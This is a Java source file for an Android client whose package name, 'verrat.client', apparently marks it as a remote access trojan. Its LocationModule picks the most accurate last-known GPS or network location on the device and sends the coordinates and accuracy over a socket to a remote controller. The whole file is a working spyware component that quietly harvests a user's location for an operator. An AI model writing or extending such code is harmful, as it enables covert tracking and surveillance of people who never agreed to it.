package com.verrat.client.modules;

import android.Manifest;
import android.content.Context;
import android.content.pm.PackageManager;
import android.location.Location;
import android.location.LocationManager;
import android.util.Log;
import androidx.core.content.ContextCompat;
import com.verrat.client.utils.SocketClient;
import org.json.JSONObject;

public class LocationModule {
    private static final String TAG = "LocationModule";
    private final Context ctx;

    public LocationModule(Context ctx) { this.ctx = ctx; }

    public void collectAndSend(SocketClient socket) {
        try {
            if (ContextCompat.checkSelfPermission(ctx, Manifest.permission.ACCESS_FINE_LOCATION)
                    != PackageManager.PERMISSION_GRANTED) return;

            LocationManager lm = (LocationManager)
                ctx.getSystemService(Context.LOCATION_SERVICE);

            Location best = null;
            for (String provider : lm.getProviders(true)) {
                Location l = lm.getLastKnownLocation(provider);
                if (l != null && (best == null || l.getAccuracy() < best.getAccuracy())) {
                    best = l;
                }
            }

            if (best != null) {
                JSONObject loc = new JSONObject();
                loc.put("lat",      best.getLatitude());
                loc.put("lng",      best.getLongitude());
                loc.put("accuracy", best.getAccuracy());
                socket.emitData("location", loc);
            }
        } catch (Exception e) {
            Log.e(TAG, "collectAndSend: " + e.getMessage());
        }
    }
}
